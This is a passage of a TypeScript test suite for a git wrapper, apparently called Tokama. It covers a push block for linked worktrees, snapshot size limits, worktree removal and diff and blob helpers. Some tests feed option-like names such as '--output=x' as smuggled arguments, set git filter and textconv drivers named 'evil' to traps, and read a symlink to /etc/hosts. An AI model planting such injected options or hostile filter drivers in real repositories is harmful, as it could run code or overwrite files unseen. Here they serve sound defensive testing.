    value(await git.blockPush(repo, worktree));
    await expect(plain(worktree, "push", `file://${bare}`, "item2")).rejects.toThrow("tokama-no-push");
    expect((await plain(bare, "branch", "--list")).trim()).toBe("");
  });

  it("blockPush also stops a push to a remote's own URL typed out, such as an ssh alias that no prefix covers", SLOW, async () => {
    const alias = "gh-work:org/orders-api.git";
    await plain(repo, "remote", "add", "work", alias);
    const worktree = join(root, "wt5");
    value(await git.worktreeAdd(repo, worktree, "item5", "HEAD"));
    value(await git.blockPush(repo, worktree));
    // The block's own error, not an ssh error for a host that does not exist.
    await expect(plain(worktree, "push", alias, "item5")).rejects.toThrow("tokama-no-push");
    await expect(plain(worktree, "push", "work", "item5")).rejects.toThrow("tokama-no-push");
    expect(await plain(worktree, "remote", "get-url", "work")).toBe(`${alias}\n`);
  });

  it("blockPush also stops a push to the URL a remote has after the person's own insteadOf rewrite", SLOW, async () => {
    await plain(repo, "config", "url.gh-work:.insteadOf", "https://github.com/");
    await plain(repo, "remote", "add", "origin", "https://github.com/org/orders-api.git");
    const worktree = join(root, "wt6");
    value(await git.worktreeAdd(repo, worktree, "item6", "HEAD"));
    value(await git.blockPush(repo, worktree));
    // The rewritten URL starts with none of the prefixes: it is blocked because the remote's resolved URL is listed.
    expect(await plain(worktree, "remote", "get-url", "origin")).toBe("gh-work:org/orders-api.git\n");
    await expect(plain(worktree, "push", "gh-work:org/orders-api.git", "item6")).rejects.toThrow("tokama-no-push");
    await expect(plain(worktree, "push", "origin", "item6")).rejects.toThrow("tokama-no-push");
  });

  it("blockPush works for a repo whose only `origin` is a section of the person's global config", SLOW, async () => {
    write(join(home, ".gitconfig"), '[remote "origin"]\n\tprune = true\n');
    expect((await plain(repo, "remote")).trim()).toBe("origin");
    const worktree = join(root, "wt8");
    value(await git.worktreeAdd(repo, worktree, "item8", "HEAD"));
    value(await git.blockPush(repo, worktree));
    await expect(plain(worktree, "push", "https://example.com/x.git", "item8")).rejects.toThrow("tokama-no-push");
  });

  it("blockPush also stops an scp-like URL typed without .git or without the user, and a git+ssh URL", SLOW, async () => {
    await plain(repo, "config", "url.gh-work:.insteadOf", "gh:");
    await plain(repo, "remote", "add", "origin", "gh:org/orders-api.git");
    await plain(repo, "remote", "add", "hub", "git@github.com:org/orders-api.git");
    const worktree = join(root, "wt7");
    value(await git.worktreeAdd(repo, worktree, "item7", "HEAD"));
    value(await git.blockPush(repo, worktree));
    for (const target of ["gh-work:org/orders-api", "gh:org/orders-api", "github.com:org/x", "git@github.com:org/x", "git+ssh://github.com/org/x", "ssh+git://github.com/org/x"]) {
      await expect(plain(worktree, "push", target, "item7"), target).rejects.toThrow("tokama-no-push");
    }
  });

  it("blockPush starts a fixed number of git processes: one more per remote, none per key", SLOW, async () => {
    for (const name of ["origin", "hub", "mirror"]) await plain(repo, "remote", "add", name, `https://example.com/${name}.git`);
    await plain(repo, "config", "remote.origin.pushurl", "https://example.com/push.git");
    const worktree = join(root, "wt-count");
    value(await git.worktreeAdd(repo, worktree, "item-count", "HEAD"));
    const started: string[] = [];
    const real = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    const counting: ProcessRunner = { run: (request) => (started.push("argv" in request.command ? request.command.argv.slice(1).join(" ") : ""), real.run(request)) };
    value(await createGit({ runner: counting }).blockPush(repo, worktree));
    // remote, the listing, the extension, one `get-url` per remote, the path of the config file, its read-back; the config probe is not counted.
    const calls = started.filter((line) => !line.includes("--get-regexp"));
    expect(calls.length, calls.join("\n")).toBe(3 + 3 + 2);
    await expect(plain(worktree, "push", "origin", "item-count")).rejects.toThrow("tokama-no-push");
    expect((await plain(worktree, "config", "--worktree", "--get-all", "url.tokama-no-push://blocked.insteadof")).trim()).toBe("https://example.com/push.git");
  });

  it("blockPush writes URLs and a remote name with quotes, backslashes, hashes and spaces so that git reads them back as they were", SLOW, async () => {
    const odd = 'https://example.com/a "b" \\ c # d ; e.git';
    await plain(repo, "remote", "add", 'we"ird', "https://example.com/x.git");
    await plain(repo, "config", "remote.we\"ird.pushurl", odd);
    const worktree = join(root, "wt-odd");
    value(await git.worktreeAdd(repo, worktree, "item-odd", "HEAD"));
    value(await git.blockPush(repo, worktree));
    expect((await plain(worktree, "config", "--worktree", "--get", 'remote.we"ird.pushurl')).trim()).toBe("tokama-no-push://blocked");
    expect((await plain(worktree, "config", "--worktree", "--get-all", "url.tokama-no-push://blocked.insteadof")).trim()).toBe(odd);
    await expect(plain(worktree, "push", 'we"ird', "item-odd")).rejects.toThrow("tokama-no-push");
  });

  it("blockPush adds to a config.worktree that git copied, even one with no final line break, and refuses one that already holds a push URL", SLOW, async () => {
    await plain(repo, "remote", "add", "origin", "https://example.com/x.git");
    const worktree = join(root, "wt-copied");
    value(await git.worktreeAdd(repo, worktree, "item-copied", "HEAD"));
    const file = (await plain(worktree, "rev-parse", "--path-format=absolute", "--git-path", "config.worktree")).trim();
    write(file, "[core]\n\tsparseCheckout = false");
    value(await git.blockPush(repo, worktree));
    expect((await plain(worktree, "config", "--worktree", "--get", "core.sparsecheckout")).trim()).toBe("false");
    await expect(plain(worktree, "push", "origin", "item-copied")).rejects.toThrow("tokama-no-push");

    const second = join(root, "wt-twice");
    value(await git.worktreeAdd(repo, second, "item-twice", "HEAD"));
    const secondFile = (await plain(second, "rev-parse", "--path-format=absolute", "--git-path", "config.worktree")).trim();
    write(secondFile, '[remote "origin"]\n\tpushurl = https://example.com/other.git\n');
    const refused = await git.blockPush(repo, second);
    expect(refused).toMatchObject({ ok: false, error: { message: expect.stringContaining("remote.origin.pushurl") } });
  });

  it("blockPush fails when the config.worktree git copied ends in an open line, which would swallow the block that is appended", SLOW, async () => {
    await plain(repo, "remote", "add", "origin", "https://example.com/x.git");
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    // The last line continues on the next line, and there is no line break after it.
    write(join(repo, ".git", "config.worktree"), "[probe]\n\tkey = value \\");
    const worktree = join(root, "wt-open");
    value(await git.worktreeAdd(repo, worktree, "item-open", "HEAD"));
    // Control: git copied the file as it is.
    expect(readFileSync(join(repo, ".git", "worktrees", "wt-open", "config.worktree"), "utf8")).toBe("[probe]\n\tkey = value \\");
    expect(await git.blockPush(repo, worktree)).toMatchObject({ ok: false, error: { message: expect.stringContaining("does not read back") } });
  });

  it("blockPush refuses a push URL in the worktree's file that is not one of the URLs of the shared config, even when the shared config has one", SLOW, async () => {
    await plain(repo, "remote", "add", "origin", "https://example.com/x.git");
    await plain(repo, "config", "remote.origin.pushurl", "https://example.com/shared-push.git");
    const worktree = join(root, "wt-other-url");
    value(await git.worktreeAdd(repo, worktree, "item-other-url", "HEAD"));
    const file = (await plain(worktree, "rev-parse", "--path-format=absolute", "--git-path", "config.worktree")).trim();
    write(file, '[remote "origin"]\n\tpushurl = https://example.com/other.git\n');
    expect(await git.blockPush(repo, worktree)).toMatchObject({ ok: false, error: { message: expect.stringContaining("remote.origin.pushurl") } });
  });

  it("blockPush accepts a push URL that git copied from the main checkout's config.worktree, because the block rewrites it too", SLOW, async () => {
    const bare = join(root, "origin5.git");
    mkdirSync(bare);
    await plain(bare, "init", "-q", "--bare");
    await plain(repo, "remote", "add", "origin", bare);
    await plain(repo, "config", "extensions.worktreeConfig", "true");
    await plain(repo, "config", "--worktree", "remote.origin.pushurl", `${bare}/`);
    const worktree = join(root, "wt-copy");
    value(await git.worktreeAdd(repo, worktree, "item-copy", "HEAD"));
    // Control: git copied the push URL into the new worktree.
    expect((await plain(worktree, "config", "--worktree", "--get-all", "remote.origin.pushurl")).trim()).toBe(`${bare}/`);
    value(await git.blockPush(repo, worktree));
    await expect(plain(worktree, "push", "origin", "item-copy")).rejects.toThrow("tokama-no-push");
    expect((await plain(bare, "branch", "--list")).trim()).toBe("");
  });

  it("restoreTree refuses a tree name that is an option", SLOW, async () => {
    expect((await git.restoreTree(repo, "HEAD^{tree}", "--help")).ok).toBe(false);
  });

  it("snapshotTree stages changed and untracked files in a temp index; the repo's index stays as it was", SLOW, async () => {
    write(join(repo, ".gitignore"), "ignored.txt\n");
    write(join(repo, "a.txt"), "two\n");
    write(join(repo, "new.txt"), "new\n");
    write(join(repo, "ignored.txt"), "secret\n");
    const before = await plain(repo, "status", "--porcelain");
    const { tree, skipped } = value(await git.snapshotTree(repo));
    expect(skipped).toEqual({ listed: [], count: 0 });
    expect(await plain(repo, "status", "--porcelain")).toBe(before);
    expect(await plain(repo, "diff", "--cached", "--name-only")).toBe("");
    expect(await plain(repo, "ls-tree", "--name-only", tree)).toBe(".gitignore\na.txt\nnew.txt\n");
    expect(await plain(repo, "show", `${tree}:a.txt`)).toBe("two\n");
    // The same tree add -A and write-tree give.
    value(await git.addAll(repo));
    expect(value(await git.writeTree(repo))).toBe(tree);
  });

  it("snapshotTree gives the tree add -A gives for deletions and awkward names, within the limits", SLOW, async () => {
    rmSync(join(repo, "a.txt"));
    for (const name of ["-n", "a b.txt", "[x]*.txt", "ünï.txt", ":(top)y"]) write(join(repo, name), `${name}\n`);
    const { tree, skipped } = value(await git.snapshotTree(repo));
    expect(skipped.count).toBe(0);
    value(await git.addAll(repo));
    expect(value(await git.writeTree(repo))).toBe(tree);
    expect(await plain(repo, "ls-tree", "--name-only", tree)).not.toContain("a.txt\n");
  });

  it("snapshotTree leaves out an untracked file over the size limit without hashing it, and reports it", SLOW, async () => {
    // Sparse: it costs no disk, and hashing it would still read every byte.
    const huge = join(repo, "dist", "app.bin");
    mkdirSync(join(repo, "dist"));
    writeFileSync(huge, "");
    truncateSync(huge, SNAPSHOT_LIMITS.fileBytes + 1);
    const objects = await plain(repo, "count-objects", "-v");
    const { tree, skipped } = value(await git.snapshotTree(repo));
    expect(skipped).toEqual({ listed: [{ path: "dist/app.bin", bytes: SNAPSHOT_LIMITS.fileBytes + 1, why: "big" }], count: 1 });
    expect(await plain(repo, "ls-tree", "-r", "--name-only", tree)).toBe("a.txt\n");
    expect(await plain(repo, "count-objects", "-v")).toBe(objects);
  });

  it("snapshotTree reports an untracked file it cannot examine, as it would be committed", SLOW, async () => {
    // A relative path that fits the OS limit, while the absolute one (with the repo's folder in front) does not.
    // PATH_MAX is 1024 on macOS and 4096 on Linux; the path with the file is just under it.
    const deep = (process.platform === "darwin" ? Array.from({ length: 5 }, () => "d".repeat(200)) : Array.from({ length: 22 }, () => "d".repeat(184))).join("/");
    const shell = createProcessRunner({ parentEnv: { PATH: process.env["PATH"] } });
    let removed: RunResult | undefined;
    try {
      const made = await shell.run({ command: { argv: ["sh", "-c", `mkdir -p ${deep} && echo x > ${deep}/y.js`] }, cwd: repo });
      expect(made.kind === "finished" && made.exitCode === 0).toBe(true);
      const { tree, skipped } = value(await git.snapshotTree(repo));
      expect(skipped).toEqual({ listed: [{ path: `${deep}/y.js`, bytes: 0, why: "unread" }], count: 1 });
      expect(await plain(repo, "ls-tree", "-r", "--name-only", tree)).toBe("a.txt\n");
    } finally {
      // The absolute path is over the OS limit, so the folder's recursive cleanup in afterEach cannot unlink it (Node 22.18 fails with ENAMETOOLONG); rm walks it with relative handles.
      removed = await shell.run({ command: { argv: ["rm", "-rf", deep.split("/")[0] ?? "d"] }, cwd: repo });
    }
    expect(removed.kind === "finished" && removed.exitCode === 0).toBe(true);
  });

  it("snapshotTree takes untracked files only up to the count limit, also under a folder named node_modules", SLOW, async () => {
    mkdirSync(join(repo, "foo", "node_modules"), { recursive: true });
    for (let i = 1; i <= 5; i++) write(join(repo, "foo", "node_modules", `f${i}.js`), `${i}\n`);
    const { tree, skipped } = value(await git.snapshotTree(repo, { ...SNAPSHOT_LIMITS, files: 2 }));
    expect(skipped.count).toBe(3);
    expect(skipped.listed.map((skip) => [skip.path, skip.why])).toEqual([
      ["foo/node_modules/f3.js", "many"],
      ["foo/node_modules/f4.js", "many"],
      ["foo/node_modules/f5.js", "many"],
    ]);
    expect(await plain(repo, "ls-tree", "-r", "--name-only", tree)).toBe("a.txt\nfoo/node_modules/f1.js\nfoo/node_modules/f2.js\n");
  });

  it("snapshotTree names only the first skipped files but counts them all, and stops at a total size limit", SLOW, async () => {
    for (let i = 0; i < 25; i++) write(join(repo, `n${String(i).padStart(2, "0")}.txt`), "12345678");
    const { skipped } = value(await git.snapshotTree(repo, { fileBytes: 100, files: 1, totalBytes: 100 }));
    expect(skipped.count).toBe(24);
    expect(skipped.listed).toHaveLength(20);
    const total = value(await git.snapshotTree(repo, { fileBytes: 100, files: 100, totalBytes: 20 }));
    expect(total.skipped.count).toBe(23);
    expect(await plain(repo, "ls-tree", "-r", "--name-only", total.tree)).toBe("a.txt\nn00.txt\nn01.txt\n");
  });

  it("worktreeRemove without force refuses a checked-out nested repo, whatever status shows of its work", SLOW, async () => {
    const source = join(root, "inner-src");
    mkdirSync(source);
    await plain(source, "init", "-q", "-b", "main");
    await plain(source, "config", "user.name", "Test");
    await plain(source, "config", "user.email", "test@example.com");
    write(join(source, "f"), "1\n");
    await plain(source, "add", "-A");
    await plain(source, "commit", "-q", "-m", "1");
    await plain(repo, "clone", "-q", source, "inner");
    write(join(repo, ".gitmodules"), '[submodule "inner"]\n\tpath = inner\n\turl = ./inner\n\tignore = all\n');
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "gitlink");
    await plain(repo, "config", "submodule.inner.ignore", "all");
    await plain(repo, "config", "diff.ignoreSubmodules", "all");
    // A nested repo that is not checked out (an empty folder) has no work to lose.
    const bare = join(root, "wt-bare");
    value(await git.worktreeAdd(repo, bare, "bare", "main"));
    value(await git.worktreeRemove(repo, bare));
    expect(existsSync(bare)).toBe(false);

    const path = join(root, "wt");
    value(await git.worktreeAdd(repo, path, "feature", "main"));
    const nested = join(path, "inner");
    await plain(path, "clone", "-q", source, nested);
    await plain(nested, "config", "user.name", "Test");
    await plain(nested, "config", "user.email", "test@example.com");

    const refused = async () => expect(await git.worktreeRemove(repo, path)).toMatchObject({ ok: false, error: { reason: "failed", message: expect.stringContaining("nested repo") } });
    // Clean as far as status can tell: still refused.
    await refused();
    // Work that status does not show, with ignore settings or without them: a commit on a branch that is not checked out, a stash.
    await plain(nested, "switch", "-q", "-c", "side");
    write(join(nested, "f"), "2\n");
    await plain(nested, "commit", "-q", "-am", "2");
    await plain(nested, "switch", "-q", "main");
    await refused();
    write(join(nested, "f"), "3\n");
    await plain(nested, "stash", "-q");
    await refused();
    expect(existsSync(nested)).toBe(true);
    // Discarding it is the person's call: force removes it.
    value(await git.worktreeRemove(repo, path, { force: true }));
    expect(existsSync(path)).toBe(false);
  });

  it("worktree add, list and remove", SLOW, async () => {
    const path = join(root, "wt");
    value(await git.worktreeAdd(repo, path, "feature", "main"));
    const head = value(await git.revParse(repo, "main"));
    expect(value(await git.worktreeList(repo))).toEqual([
      { path: repo, head, branch: "refs/heads/main", detached: false, bare: false },
      { path, head, branch: "refs/heads/feature", detached: false, bare: false },
    ]);
    write(join(path, "a.txt"), "dirty\n");
    expect(await git.worktreeRemove(repo, path)).toMatchObject({ ok: false, error: { reason: "failed" } });
    value(await git.worktreeRemove(repo, path, { force: true }));
    expect(value(await git.worktreeList(repo))).toHaveLength(1);
    expect(existsSync(path)).toBe(false);
  });

  it("cleanIgnored removes ignored files at the top of a linked worktree only", SLOW, async () => {
    write(join(repo, ".gitignore"), "node_modules/\n*.log\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "ignore");
    const path = join(root, "wt");
    value(await git.worktreeAdd(repo, path, "feature", "main"));
    mkdirSync(join(path, "node_modules", ".bin"), { recursive: true });
    write(join(path, "node_modules", ".bin", "vitest"), "#!/bin/sh\nexit 0\n", 0o755);
    write(join(path, "debug.log"), "x\n");
    write(join(path, "new.txt"), "untracked, not ignored\n");
    write(join(path, "a.txt"), "changed\n");
    value(await git.cleanIgnored(path));
    expect(existsSync(join(path, "node_modules"))).toBe(false);
    expect(existsSync(join(path, "debug.log"))).toBe(false);
    expect(readFileSync(join(path, "new.txt"), "utf8")).toBe("untracked, not ignored\n");
    expect(readFileSync(join(path, "a.txt"), "utf8")).toBe("changed\n");

    // The main worktree, a subfolder, and a worktree whose .git file is gone are all refused.
    write(join(repo, "main.log"), "x\n");
    expect(await git.cleanIgnored(repo)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    mkdirSync(join(path, "sub"));
    expect(await git.cleanIgnored(join(path, "sub"))).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    const inside = join(repo, "inner");
    value(await git.worktreeAdd(repo, inside, "inner", "main"));
    rmSync(join(inside, ".git"));
    expect(await git.cleanIgnored(inside)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
    expect(existsSync(join(repo, "main.log"))).toBe(true);
  });

  it("returns git output above the runner's file cap whole, with no cut mark", SLOW, async () => {
    const small = createGit({ runner: createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home }, maxFileBytes: 64 * 1024 }) });
    const base = value(await small.revParse(repo, "HEAD^{tree}"));
    for (let i = 0; i < 4000; i++) write(join(repo, `f${String(i).padStart(5, "0")}-${"x".repeat(40)}.txt`), "a\n");
    value(await small.addAll(repo));
    const tree = value(await small.writeTree(repo));
    const listing = value(await small.diffTreeRaw(repo, base, tree));
    expect(listing).toHaveLength(4000);
    const patch = value(await small.diffTrees(repo, base, tree));
    expect(patch.length).toBeGreaterThan(256 * 1024);
    expect(patch).not.toContain("cut by Tokama");
  });

  it("diffTreeRaw lists changed paths with blob ids; diffTrees shows the text diff between two trees", SLOW, async () => {
    const base = value(await git.revParse(repo, "HEAD^{tree}"));
    write(join(repo, "a.txt"), "two\n");
    write(join(repo, "new file.txt"), "x\n");
    value(await git.addAll(repo));
    const tree = value(await git.writeTree(repo));
    const blob = (await plain(repo, "rev-parse", ":a.txt")).trim();
    expect(value(await git.diffTreeRaw(repo, base, tree))).toEqual([
      { path: "a.txt", status: "M", oldMode: "100644", newMode: "100644", oldBlob: expect.stringMatching(/^[0-9a-f]{40,64}$/), newBlob: blob },
      { path: "new file.txt", status: "A", oldMode: "000000", newMode: "100644", oldBlob: null, newBlob: expect.stringMatching(/^[0-9a-f]{40,64}$/) },
    ]);
    expect(value(await git.diffTrees(repo, base, tree))).toContain("-one\n+two\n");
    expect(await git.diffTreeRaw(repo, "--output=x", tree)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("catBlob reads a file of a tree, cuts at the byte limit, and refuses an option or a missing path", SLOW, async () => {
    write(join(repo, "a.txt"), "two lines\nsecond\n");
    value(await git.addAll(repo));
    const tree = value(await git.writeTree(repo));
    expect(value(await git.catBlob(repo, tree, "a.txt", 1000))).toEqual({ text: "two lines\nsecond\n", cut: false });
    expect(value(await git.catBlob(repo, tree, "a.txt", 3))).toEqual({ text: "two", cut: true });
    expect(await git.catBlob(repo, tree, "missing.txt", 1000)).toMatchObject({ ok: false });
    expect(await git.catBlob(repo, "--output=x", "a.txt", 1000)).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("catBlob fails for a folder and a nested-repo entry, gives the text of a symlink without following it, and runs no filter or textconv driver", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, "init", "-q", "-b", "main");
    await plain(inner, "config", "user.name", "Test");
    await plain(inner, "config", "user.email", "test@example.com");
    write(join(inner, "f"), "1\n");
    await plain(inner, "add", "-A");
    await plain(inner, "commit", "-q", "-m", "1");
    mkdirSync(join(repo, "dir"));
    write(join(repo, "dir", "b.txt"), "b\n");
    symlinkSync("/etc/hosts", join(repo, "link"));
    write(join(repo, "c.dat"), "plain\n");
    write(join(repo, ".gitattributes"), "c.dat filter=evil diff=evil\n");
    await plain(repo, "config", "filter.evil.smudge", trap("blob-smudge"));
    await plain(repo, "config", "filter.evil.clean", trap("blob-clean"));
    await plain(repo, "config", "diff.evil.textconv", trap("blob-textconv"));
    clearMarker("blob-clean");
    // `add` itself would run the clean filter; the tree is built with the filter off, as plain data.
    await plain(repo, "-c", "filter.evil.clean=cat", "add", "-A");
    const tree = value(await git.writeTree(repo));
    clearMarker("blob-clean");
    expect(await git.catBlob(repo, tree, "dir", 1000)).toMatchObject({ ok: false });
    expect(await git.catBlob(repo, tree, "inner", 1000)).toMatchObject({ ok: false });
    expect(value(await git.catBlob(repo, tree, "link", 1000))).toEqual({ text: "/etc/hosts", cut: false });
    expect(value(await git.catBlob(repo, tree, "c.dat", 1000))).toEqual({ text: "plain\n", cut: false });
    for (const name of ["blob-smudge", "blob-clean", "blob-textconv"]) expect(ran(name), name).toBe(false);
  });

  it("diffPatch writes an empty context line with its leading space, whatever diff.suppressBlankEmpty says, and can be limited to paths", SLOW, async () => {
    write(join(repo, "a.txt"), "one\n\ntwo\n");
    write(join(repo, "b.txt"), "x\n");
    value(await git.addAll(repo));
    await plain(repo, "commit", "-q", "-m", "more");
    const from = value(await git.revParse(repo, "HEAD^{tree}"));
    write(join(repo, "a.txt"), "one\n\ntwo\nthree\n");
    write(join(repo, "b.txt"), "y\n");
    value(await git.addAll(repo));
    const tree = value(await git.writeTree(repo));
    await plain(repo, "config", "diff.suppressBlankEmpty", "true");
    const all = value(await git.diffPatch(repo, from, tree, 100_000)).text;
    expect(all.split("\n")).toContain(" ");
    expect(all).toContain("diff --git a/b.txt b/b.txt");
    const only = value(await git.diffPatch(repo, from, tree, 100_000, ["b.txt"])).text;
    expect(only).toContain("diff --git a/b.txt b/b.txt");
    expect(only).not.toContain("a.txt");
    // A pathspec is taken as a literal name: a star or a magic prefix selects nothing else.
    expect(value(await git.diffPatch(repo, from, tree, 100_000, ["*.txt"])).text).toBe("");
    // An empty list is no file, not every file.
    expect(value(await git.diffPatch(repo, from, tree, 100_000, []))).toEqual({ text: "", cut: false });
  });

  it("tree diffs show every line when the change adds a .gitattributes with -diff or binary", SLOW, async () => {
    const from = value(await git.revParse(repo, "HEAD^{tree}"));
    write(join(repo, "a.txt"), "two\n");
    write(join(repo, ".gitattributes"), "* -diff\n* binary\n");
    value(await git.addAll(repo));
    const tree = value(await git.writeTree(repo));
    // Control: plain git reads the attributes from the worktree and hides the lines.
    expect(await plain(repo, "diff", from, tree)).toContain("Binary files");
    const patch = value(await git.diffTrees(repo, from, tree));
    if (!gitAtLeast(ATTR_SOURCE_GIT_VERSION)) {
      // No --attr-source on this git: the lines stay hidden, and the git_attributes flag (see the
      // integrity flags test for an older git) is what warns about the changed .gitattributes.
      expect(patch).toContain("Binary files");
      expect(patch).not.toContain("-one\n+two\n");
      return;
    }
    expect(patch).toContain("-one\n+two\n");
    expect(patch).not.toContain("Binary files");
    const shown = value(await git.diffPatch(repo, from, tree, 100_000)).text;
    expect(shown).toContain("-one\n+two\n");
    expect(shown).not.toContain("Binary files");
    expect(value(await git.diffFiles(repo, from, tree))).toEqual([
      expect.objectContaining({ path: ".gitattributes", status: "A", added: 2, removed: 0 }),
      expect.objectContaining({ path: "a.txt", status: "M", added: 1, removed: 1 }),
    ]);
  });

  it("diffFiles in one call gives what two calls (raw, then numstat) give, with renames, binary files, odd names, mode changes and deletions", SLOW, async () => {
    const lines = (n: number) => Array.from({ length: n }, (_, i) => `line ${i}\n`).join("");
    write(join(repo, ":colon.txt"), lines(30));
    write(join(repo, "tab\there.txt"), lines(5));
    write(join(repo, "gone.txt"), "gone\n");
    write(join(repo, "mode.sh"), "echo\n");
    write(join(repo, "bin.dat"), "a\0b\0");
    write(join(repo, "1\t2\t3.txt"), "looks like a count\n");
    await plain(repo, "add", "-A");
    await plain(repo, "commit", "-q", "-m", "more");
    const from = value(await git.revParse(repo, "HEAD^{tree}"));
    // A rename onto a name that starts with a colon is the case a walk by field start would get wrong.
    await plain(repo, "mv", ":colon.txt", ":renamed.txt");
    write(join(repo, ":renamed.txt"), `${lines(30)}more\n`);
    await plain(repo, "mv", "tab\there.txt", "5 6 7.txt");
    rmSync(join(repo, "gone.txt"));
    chmodSync(join(repo, "mode.sh"), 0o755);
    write(join(repo, "bin.dat"), "a\0b\0c\0");
    write(join(repo, "new.txt"), "");
    write(join(repo, "a.txt"), "two\n");
    value(await git.addAll(repo));
    const to = value(await git.writeTree(repo));

    const one = value(await git.diffFiles(repo, from, to));
    const common = ["-z", "--no-abbrev", "--find-renames", "-O/dev/null", "--no-relative", ...DIFF_SAFE, "--ignore-submodules=none", from, to, "--"];
    const raw = parseDiffRaw(await plain(repo, "diff", "--raw", ...common));
    const counts = new Map(parseNumstatRenames(await plain(repo, "diff", "--numstat", ...common)).map((entry) => [entry.path, entry]));
    const two = raw.map((entry) => ({ ...entry, added: counts.get(entry.path)?.added ?? null, removed: counts.get(entry.path)?.removed ?? null }));
    expect(one).toEqual(two);
    // The fixture covers what it claims to.
    expect(one.map((entry) => entry.status).sort()).toEqual(["A", "D", "M", "M", "M", "R", "R"]);
    expect(one.find((entry) => entry.path === ":renamed.txt")).toMatchObject({ status: "R", oldPath: ":colon.txt", added: 1, removed: 0 });
    expect(one.find((entry) => entry.path === "bin.dat")).toMatchObject({ added: null, removed: null });
  });

  it("splitRawAndNumstat walks the records: a path that starts with a colon or looks like a count is not taken for the other part", () => {
    const meta = (status: string) => `:100644 100644 ${"a".repeat(40)} ${"b".repeat(40)} ${status}`;
    const out = [meta("M"), "a.txt", meta("R90"), ":old", ":new", "1\t2\ta.txt", "3\t4\t", ":old", ":new", ""].join("\0");
    const { raw, numstat } = splitRawAndNumstat(out);
    expect(raw).toBe([meta("M"), "a.txt", meta("R90"), ":old", ":new", ""].join("\0"));
    expect(numstat).toBe(["1\t2\ta.txt", "3\t4\t", ":old", ":new", ""].join("\0"));
    expect(splitRawAndNumstat("")).toEqual({ raw: "", numstat: "" });
    expect(splitRawAndNumstat(["1\t2\ta.txt", ""].join("\0"))).toEqual({ raw: "", numstat: "1\t2\ta.txt\0" });
  });

  it("on a git older than 2.41 the tree diffs run without --attr-source, and read an unreadable version the same way", SLOW, async () => {
    const real = createProcessRunner({ parentEnv: { PATH: process.env["PATH"], HOME: home } });
    for (const version of ["git version 2.40.4", "not git"]) {
      const argvs: (readonly string[])[] = [];
      const old = createGit({
        runner: {
          run: (request) => {
            if (!("argv" in request.command)) throw new Error("expected an argv command");
            argvs.push(request.command.argv);
            if (!request.command.argv.includes("--version")) return real.run(request);
            if (request.stdout?.file !== undefined) writeFileSync(request.stdout.file, `${version}\n`);
            return Promise.resolve({ kind: "finished", pid: 1, exitCode: 0, signal: null, timedOut: false, aborted: false, startedAt: 0, endedAt: 0, durationMs: 0 });
          },
        },
      });
      const from = value(await git.revParse(repo, "HEAD^{tree}"));
      write(join(repo, "a.txt"), "two\n");
      value(await git.addAll(repo));
      const tree = value(await git.writeTree(repo));
      value(await old.diffTrees(repo, from, tree));
      value(await old.diffPatch(repo, from, tree, 100_000));
      value(await old.diffFiles(repo, from, tree));
      const diffs = argvs.filter((argv) => argv.includes("diff"));
      expect(diffs).toHaveLength(3);
      for (const argv of diffs) expect(argv.some((arg) => arg.startsWith("--attr-source"))).toBe(false);
      // The version is read once, not per diff.
      expect(argvs.filter((argv) => argv.includes("--version"))).toHaveLength(1);
      await plain(repo, "reset", "-q", "--hard");
    }
  });

  it("tree diffs list a changed nested-repo pointer whatever the submodule-ignore settings say", SLOW, async () => {
    const inner = join(repo, "inner");
    mkdirSync(inner);
    await plain(inner, "init", "-q", "-b", "main");
    await plain(inner, "config", "user.name", "Test");
    await plain(inner, "config", "user.email", "test@example.com");
    write(join(inner, "f"), "1\n");
    await plain(inner, "add", "-A");
    await plain(inner, "commit", "-q", "-m", "1");
    await plain(repo, "add", "inner");
    write(join(repo, ".gitmodules"), '[submodule "inner"]\n\tpath = inner\n\turl = ./inner\n\tignore = all\n');
    await plain(repo, "add", ".gitmodules");
    await plain(repo, "commit", "-q", "-m", "gitlink");
    const base = value(await git.revParse(repo, "HEAD^{tree}"));
    write(join(inner, "f"), "2\n");
    await plain(inner, "commit", "-q", "-am", "2");
    // .gitmodules ignore=all makes a plain `add` skip the pointer.
    await plain(repo, "add", "--force", "inner");
    const tree = value(await git.writeTree(repo));
    // HOME is the test's empty dir, so this is the temp global config.
    await plain(repo, "config", "--global", "diff.ignoreSubmodules", "all");
    await plain(repo, "config", "diff.ignoreSubmodules", "all");
    await plain(repo, "config", "submodule.inner.ignore", "all");

    expect(await plain(repo, "diff", "--raw", base, tree)).toBe("");
    expect(value(await git.diffFiles(repo, base, tree))).toEqual([expect.objectContaining({ path: "inner", status: "M" })]);
    expect(value(await git.diffTreeRaw(repo, base, tree))).toEqual([expect.objectContaining({ path: "inner", status: "M", newMode: "160000" })]);
    expect(value(await git.diffNames(repo, base, tree))).toEqual(["inner"]);
    expect(value(await git.diffTrees(repo, base, tree))).toContain("+Subproject commit ");
    expect(value(await git.diffPatch(repo, base, tree, 100_000)).text).toContain("+Subproject commit ");
  });

  it("configList: one file's entries in file order, valueless keys alone, no includes", SLOW, async () => {
    const file = join(root, "listed.config");
    write(join(root, "included.config"), "[core]\n\tpager = less\n");
    write(file, `[core]\n\tHooksPath = hooks\n[alias]\n\tflag\n[include]\n\tpath = ${join(root, "included.config")}\n[core]\n\thooksPath = other\n`);
    expect(value(await git.configList(file))).toEqual(["core.hookspath\nhooks", "alias.flag", `include.path\n${join(root, "included.config")}`, "core.hookspath\nother"]);
    expect(await git.configList(join(root, "missing.config"))).toMatchObject({ ok: false, error: { reason: "failed" } });
    write(join(root, "bad.config"), "[broken");
    expect(await git.configList(join(root, "bad.config"))).toMatchObject({ ok: false, error: { reason: "failed" } });
    expect(await git.configList("listed.config")).toMatchObject({ ok: false, error: { reason: "invalid-argument" } });
  });

  it("refs lists branches and tags with the object each points at, and nothing else", SLOW, async () => {
    const head = (await plain(repo, "rev-parse", "HEAD")).trim();
    await plain(repo, "branch", "side");
    await plain(repo, "tag", "v1");
